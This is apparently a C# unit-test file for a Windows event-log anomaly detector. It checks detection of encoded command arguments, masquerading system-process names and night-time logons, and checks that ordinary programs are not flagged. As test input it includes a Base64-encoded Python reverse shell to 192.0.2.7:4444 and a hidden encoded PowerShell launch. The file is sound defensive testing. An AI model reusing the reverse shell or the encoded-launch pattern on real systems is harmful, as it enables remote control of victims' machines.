using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>
    /// Review of wave 5, finding 1: a plain Notepad start was reported as „Payload Criptat… Cobalt Strike”, and Teams in AppData as a disguised explorer.exe, because the
    /// whole message was measured and searched. The events here are as Windows writes them.
    /// </summary>
    public class AnomalyEngineFieldsTests
    {
        private static List<DetectedIssue> Detect(params ParsedEvent[] events) => new AnomalyDetectionEngine().DetectAnomalies(events);

        /// <summary>Bytes that look encrypted, the same at every run.</summary>
        private static byte[] Noise(int count) { var b = new byte[count]; new Random(7).NextBytes(b); return b; }
        private static string Base64(string text) => Convert.ToBase64String(Encoding.UTF8.GetBytes(text));
        private static string Url64(byte[] bytes) => Convert.ToBase64String(bytes).TrimEnd('=').Replace('+', '-').Replace('/', '_');
        private static string Encoded(string script) => Convert.ToBase64String(Encoding.Unicode.GetBytes(script));

        private const string EdgeUpdate = @"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe";
        private const string UpdaterXml = "<?xml version=\"1.0\" encoding=\"UTF-8\"?><request protocol=\"3.0\" updater=\"Omaha\" updaterversion=\"1.3.195.31\" shell_version=\"1.3.195.31\" ismachine=\"1\" " +
                                          "sessionid=\"{A1B2C3D4-0000-4000-8000-000000000001}\" installsource=\"taskmgr\"><hw physmemory=\"16\" sse=\"1\"/><os platform=\"win\" version=\"10.0.22631.4460\" arch=\"x64\"/></request>";

        /// <summary>Ordinary starts with a long or varied text in them. In every one of them the message, as a text, is over 4,8: this is what the old rule accused.</summary>
        public static TheoryData<string, string, string> HonestStarts() => new()
        {
            { "Notepad", @"C:\Windows\System32\notepad.exe", "\"C:\\Windows\\System32\\notepad.exe\" " },
            { "un document în Word", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\" /n \"C:\\Users\\user\\Documents\\Raport 2026 (final).docx\" /o \"\"" },
            { "actualizarea Edge (XML în Base64)", EdgeUpdate, $"\"{EdgeUpdate}\" /ping {Base64(UpdaterXml)}" },
            { "actualizarea Chrome, instalată de utilizator", @"C:\Users\user\AppData\Local\Google\Update\GoogleUpdate.exe", $"\"C:\\Users\\user\\AppData\\Local\\Google\\Update\\GoogleUpdate.exe\" /ping {Base64(UpdaterXml)}" },
            { "procesul grafic al browserului", @"C:\Program Files\Google\Chrome\Application\chrome.exe",
              "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --type=gpu-process --gpu-preferences=UAAAAAAAAADgAAAEAAAAAAAAAAAAAAAAAABgAAEAAAAAAAAAAAAAAAAAAAACAAAAAAAAAAAAAAAAAAAAAAAAABAAAAAAAAAAEAAAAAAAAAAIAAAAAAAAAAgAAAAAAAAA --field-trial-handle=2024,i,12345678901234567890,9876543210987654321,262144 --variations-seed-version=20261118-180128.544000 --mojo-platform-channel-handle=2016 /prefetch:2" },
            { "browser deschis pentru conectare", @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
              $"\"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe\" --single-argument https://login.example.invalid/common/oauth2/v2.0/authorize?client_id=a1b2c3d4-0000-4000-8000-000000000001&state={Url64(Noise(300))}&code_challenge={Url64(Noise(32))}" },
            { "o întâlnire Zoom, cu jeton de acces", @"C:\Users\user\AppData\Roaming\Zoom\bin\Zoom.exe", $"\"C:\\Users\\user\\AppData\\Roaming\\Zoom\\bin\\Zoom.exe\" \"--url=zoommtg://win.launch?h.domain=example.invalid&zak={Url64(Noise(200))}\"" },
            { "un client cu jeton de acces", @"C:\Program Files\kubectl\kubectl.exe", $"kubectl.exe --token=eyJhbGciOiJSUzI1NiJ9.{Url64(Encoding.UTF8.GetBytes("{\"sub\":\"ana\",\"exp\":1790000000}"))}.{Url64(Noise(256))} get pods" },
            { "o verificare de amprentă", @"C:\Windows\System32\certutil.exe", "certutil -hashfile C:\\kit\\setup.exe SHA512" },
            { "un pachet cu amprentă SHA-512 și GUID", @"C:\Windows\System32\msiexec.exe",
              "msiexec.exe /i {A1B2C3D4-0000-4000-8000-000000000001} /qn HASH=ddaf35a193617abacc417349ae20413112e6fa4e89a97ea20a9eeee64b55d39a2192992a274fc1a836ba3c23a3feebbd454d4423643ce80e2a9ac94fa54ca49f TRANSFORMS=:1033;{0F1E2D3C-0000-4000-8000-000000000002}" },
            { "o aplicație Java pornită din browser", @"C:\Program Files (x86)\Java\jre1.8.0_401\bin\jp2launcher.exe",
              $"jp2launcher.exe -secure -javaws -jre \"C:\\Program Files (x86)\\Java\\jre1.8.0_401\" -vma {Base64("-classpath\0C:\\Program Files (x86)\\Java\\jre1.8.0_401\\lib\\deploy.jar\0-Djava.security.policy=file:C:\\Program Files (x86)\\Java\\jre1.8.0_401\\lib\\security\\javaws.policy\0")} -ma LW5vLWNoZWNr" },
            { "un fișier cu nume lung, ales de altcineva", @"C:\Windows\System32\notepad.exe", $"notepad.exe C:\\Users\\user\\Downloads\\{Url64(Noise(120))}.txt" },
        };

        [Theory]
        [MemberData(nameof(HonestStarts))]
        public void An_ordinary_start_is_not_an_encoded_command(string what, string program, string line)
        {
            var e = Started(program, line);
            Assert.True(AnomalyDetectionEngine.CalculateShannonEntropy(e.Message) >= 4.8, what);
            Assert.Empty(Detect(e));
            Assert.Empty(Detect(MessageOnly(Started(program, line))));
            Assert.Empty(Detect(SysmonStarted(program, line)));
        }

        [Fact]
        public void None_of_the_ordinary_command_lines_is_an_anomaly() =>
            Assert.Empty(Detect(OrdinaryCommands.All.Select(c => Started(OrdinaryCommands.ImageOf(c.Line), c.Line, OrdinaryCommands.Full(c.Parent))).ToArray()));

        [Fact]
        public void Pictures_certificates_and_signatures_inside_a_script_are_not_payloads()
        {
            var picture = Convert.ToBase64String([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, .. Noise(900)]);
            var certificate = Convert.ToBase64String([0x30, 0x82, 0x03, 0x5A, .. Noise(900)]);
            Assert.Empty(Detect(Script($"$logo.Source = [Convert]::FromBase64String('{picture}')")));
            Assert.Empty(Detect(Script($"$cert = '{certificate}'\r\nImport-Certificate -FilePath C:\\kit\\ca.cer")));
            Assert.Empty(Detect(Script("Get-Service\r\n# SIG # Begin signature block\r\n# " + Convert.ToBase64String(Noise(1200)) + "\r\n# SIG # End signature block")));
            Assert.Empty(Detect(Script("# " + Convert.ToBase64String(Noise(600)) + "\r\nGet-ChildItem C:\\Rapoarte")));   // a comment does nothing
        }

        private static DetectedIssue OnlyEncoded(ParsedEvent e)
        {
            var issue = Assert.Single(Detect(e));
            Assert.Contains("Entropie", issue.Title);   // the page of the risk score counts them by this word
            Assert.Equal("Medium", issue.Severity);
            Assert.Equal("T1027", issue.MitreTechniqueId);
            Assert.Contains("nu este o dovadă de atac", issue.Explanation);
            foreach (var word in new[] { "Cobalt", "shellcode", "Payload", "malware" }) Assert.DoesNotContain(word, issue.Title + issue.Explanation, StringComparison.OrdinalIgnoreCase);
            Assert.Same(e, Assert.Single(issue.RelatedEvents));
            return issue;
        }

        [Fact]
        public void An_encrypted_or_compressed_argument_is_reported_with_what_was_measured()
        {
            var line = $"loader.exe --run={Convert.ToBase64String(Noise(300))}";
            var issue = OnlyEncoded(Started(@"C:\Users\user\Downloads\loader.exe", line));
            Assert.Contains("400 de caractere", issue.Explanation);
            Assert.Contains("loader.exe", issue.Explanation);
            Assert.Contains("Security 4688", issue.Explanation);
            Assert.Contains("nu sunt text", issue.Explanation);
            OnlyEncoded(Translated(Started(@"C:\Users\user\Downloads\loader.exe", line)));
            OnlyEncoded(MessageOnly(Started(@"C:\Users\user\Downloads\loader.exe", line)));
            OnlyEncoded(SysmonStarted(@"C:\Users\user\Downloads\loader.exe", line));
            // inside the quotation marks of another command
            OnlyEncoded(Started(@"C:\Windows\System32\cmd.exe", $"cmd.exe /c \"loader.exe \\\"{Convert.ToBase64String(Noise(300))}\\\"\""));
        }

        [Fact]
        public void The_first_decoded_bytes_are_named()
        {
            Assert.Contains("program Windows (MZ)", OnlyEncoded(Script($"$b = [Convert]::FromBase64String('{Convert.ToBase64String([0x4D, 0x5A, 0x90, 0x00, .. Noise(900)])}')")).Explanation);
            var gzip = Convert.ToBase64String([0x1F, 0x8B, 0x08, 0x00, .. Noise(900)]);
            Assert.Contains("gzip", OnlyEncoded(Script($"$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String(\"{gzip}\"));")).Explanation);
            // the same text on lines of 64 characters
            var lines = string.Join("\r\n", Enumerable.Range(0, (gzip.Length + 63) / 64).Select(i => gzip.Substring(i * 64, Math.Min(64, gzip.Length - i * 64))));
            Assert.Contains("gzip", OnlyEncoded(Script($"$text = @'\r\n{lines}\r\n'@")).Explanation);
            // hidden once more, inside -EncodedCommand
            var hidden = OnlyEncoded(Started(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", $"powershell -nop -w hidden -enc {Encoded($"$s=[Convert]::FromBase64String('{gzip}')")}"));
            Assert.Contains("Textul decodat al comenzii", hidden.Explanation);
            // a line of the PowerShell history from a triage collection
            OnlyEncoded(new ParsedEvent { EventId = 20109, ProviderName = "Triage-PowerShellHistory", MachineName = Host, Message = "x", XmlData = $"<PSHistory><User>ana</User><Command>$b='{gzip}'</Command></PSHistory>", TimeCreated = T0 });
        }

        [Fact]
        public void Readable_text_in_Base64_matters_only_for_a_program_that_runs_it()
        {
            var code = Base64("import socket,subprocess\ns=socket.socket()\ns.connect(('192.0.2.7',4444))\nwhile True:\n    d=s.recv(1024)\n    s.send(subprocess.check_output(d,shell=True))\n");
            var issue = OnlyEncoded(Started(@"C:\Python312\python.exe", $"python -c \"import base64;exec(base64.b64decode('{code}'))\""));
            Assert.Contains("Textul decodat începe cu: „import socket,subprocess", issue.Explanation);
            Assert.Empty(Detect(Started(@"C:\Program Files\Produs\updater.exe", $"updater.exe --report {code}")));
        }

        // ---------------------------------------------------------------- the name of a system process in another folder

        [Fact]
        public void Teams_in_AppData_started_by_Explorer_is_not_a_disguised_process()
        {
            Assert.Empty(Detect(Started(@"C:\Users\user\AppData\Local\Microsoft\Teams\current\Teams.exe", "\"C:\\Users\\user\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe\" --process-start-args \"--system-initiated\"")));
            Assert.Empty(Detect(Started(@"C:\Users\user\AppData\Local\Programs\editor\editor.exe", "editor.exe C:\\Users\\user\\Desktop\\svchost.exe.txt", parent: @"C:\Windows\System32\svchost.exe")));
            Assert.Empty(Detect(Started(@"C:\Windows\System32\cmd.exe", "cmd.exe /c dir C:\\Users\\user\\AppData\\Local\\Temp\\svchost.exe")));
        }

        [Theory]
        [InlineData(@"C:\Windows\System32\svchost.exe")]
        [InlineData(@"c:\windows\system32\LSASS.EXE")]
        [InlineData(@"C:\Windows\SysWOW64\svchost.exe")]
        [InlineData(@"C:\Windows\explorer.exe")]
        [InlineData(@"C:\Windows\SysWOW64\explorer.exe")]
        [InlineData(@"\SystemRoot\System32\smss.exe")]
        [InlineData(@"\??\C:\Windows\system32\csrss.exe")]
        [InlineData(@"\Device\HarddiskVolume3\Windows\System32\services.exe")]
        [InlineData(@"\Device\VhdHardDisk{a1b2c3d4-0000-4000-8000-000000000001}\Windows\System32\svchost.exe")]
        [InlineData(@"C:\Windows\WinSxS\amd64_microsoft-windows-services-svchost_31bf3856ad364e35_10.0.22621.1_none_0000000000000000\svchost.exe")]
        [InlineData(@"C:\Windows\servicing\LCU\Package_for_RollupFix~31bf3856ad364e35~amd64~~22621.4460.1.7\amd64_microsoft-windows-explorer\f\explorer.exe")]
        [InlineData(@"C:\Windows\SoftwareDistribution\Download\0000\winlogon.exe")]
        [InlineData(@"C:\$WINDOWS.~BT\NewOS\Windows\System32\svchost.exe")]
        [InlineData(@"C:\$WINDOWS.~BT\Sources\SafeOS\SafeOS.Mount\Windows\System32\wininit.exe")]
        [InlineData(@"C:\$WINDOWS.~BT\NewOS\Windows\explorer.exe")]
        [InlineData(@"C:\Windows.old\Windows\System32\taskhostw.exe")]
        [InlineData(@"C:\ProgramData\Microsoft\Windows\Containers\BaseImages\a1b2c3d4-0000-4000-8000-000000000001\Files\Windows\System32\svchost.exe")]
        [InlineData(@"C:\Users\user\Documents\mysvchost.exe")]
        [InlineData(@"C:\Program Files\Explorer++\Explorer++.exe")]
        public void A_system_process_where_Windows_keeps_it_or_another_name_is_not_reported(string program)
        {
            Assert.Empty(Detect(Started(program, program + " -k netsvcs")));
            Assert.Empty(Detect(SysmonStarted(program, program)));
        }

        [Theory]
        [InlineData(@"C:\Users\user\AppData\Local\Temp\svchost.exe", "High")]
        [InlineData(@"C:\ProgramData\lsass.exe", "High")]
        [InlineData(@"C:\Users\Public\explorer.exe", "High")]
        [InlineData(@"C:\Windows\svchost.exe", "High")]
        [InlineData(@"C:\Windows\Temp\winlogon.exe", "High")]
        [InlineData(@"C:\$WINDOWS.~BT\svchost.exe", "High")]
        [InlineData(@"\Device\HarddiskVolume3\Users\user\Downloads\csrss.exe", "High")]
        [InlineData(@"\Device\Mup\SRV01\kit\services.exe", "High")]
        [InlineData(@"D:\kit\runtimebroker.exe", "High")]
        [InlineData(@"C:\Program Files\Produs\services.exe", "Medium")]
        public void A_system_process_name_in_another_folder_is_reported_with_its_path(string program, string severity)
        {
            foreach (var e in new[] { Started(program, null), Translated(Started(program, null)), MessageOnly(Started(program, null)), SysmonStarted(program, program) })
            {
                var issue = Assert.Single(Detect(e));
                Assert.Contains("Masquerading", issue.Title);   // the page of the risk score counts them by this word
                Assert.Equal(severity, issue.Severity);
                Assert.Equal("T1036.005", issue.MitreTechniqueId);
                Assert.Contains(program, issue.Explanation);
                Assert.Contains("nu o dovedesc", issue.Explanation);
            }
        }

        [Fact]
        public void The_list_of_running_programs_is_judged_by_the_path_of_the_program()
        {
            ParsedEvent Row(string name, string path) => new()
            {
                EventId = 20107, ProviderName = "Triage-ProcessList", MachineName = Host, TimeCreated = T0, Message = $"[Proces Activ] PID: 4 | Nume: {name} | Cale: {path} | SHA256: 00 | Producător: Microsoft",
                XmlData = $"<Process><PID>4</PID><Name>{name}</Name><Path>{path}</Path><SHA256>00</SHA256></Process>",
            };
            Assert.Empty(Detect(Row("svchost.exe", @"C:\Windows\System32\svchost.exe"), Row("svchost.exe", ""), Row("explorer.exe", @"C:\Windows\explorer.exe"), Row("Teams.exe", @"C:\Users\user\AppData\Local\Microsoft\Teams\current\Teams.exe")));
            Assert.Equal("High", Assert.Single(Detect(Row("svchost.exe", @"C:\Users\user\AppData\Roaming\svchost.exe"))).Severity);
        }

        // ---------------------------------------------------------------- logons at night

        private static ParsedEvent LoggedOnAt(int hour, string user, int type)
        {
            var e = LoggedOn(user, type);
            e.TimeCreated = new DateTime(2026, 11, 20, hour, 30, 0, DateTimeKind.Local);
            return e;
        }

        [Theory]
        [InlineData("SYSTEM", 5)]
        [InlineData("ana", 3)]        // a mapped drive
        [InlineData("ana", 4)]        // a scheduled task
        [InlineData("LAB-PC$", 3)]
        [InlineData("DWM-1", 2)]      // Windows' own desktop session, made at every logon
        [InlineData("UMFD-4", 2)]
        public void What_Windows_does_at_night_is_not_somebody_at_the_computer(string account, int type) => Assert.Empty(Detect(LoggedOnAt(2, account, type)));

        [Fact]
        public void A_person_at_night_is_context_without_a_technique()
        {
            var issue = Assert.Single(Detect(LoggedOnAt(2, "ana", 10), LoggedOnAt(9, "ana", 2), LoggedOnAt(23, "ana", 2)));
            Assert.Contains("Nocturnă", issue.Title);
            Assert.Equal("Info", issue.Severity);
            Assert.Equal("", issue.MitreTechniqueId);   // an ordinary logon is no use of a technique
            Assert.Contains("02:30:00, ora acestui calculator", issue.Explanation);
            Assert.Contains("prin Remote Desktop", issue.Explanation);
            Assert.Empty(Detect(new ParsedEvent { EventId = 4624, Message = "TargetUserName: ana" }));   // no time, no night
        }
    }
}
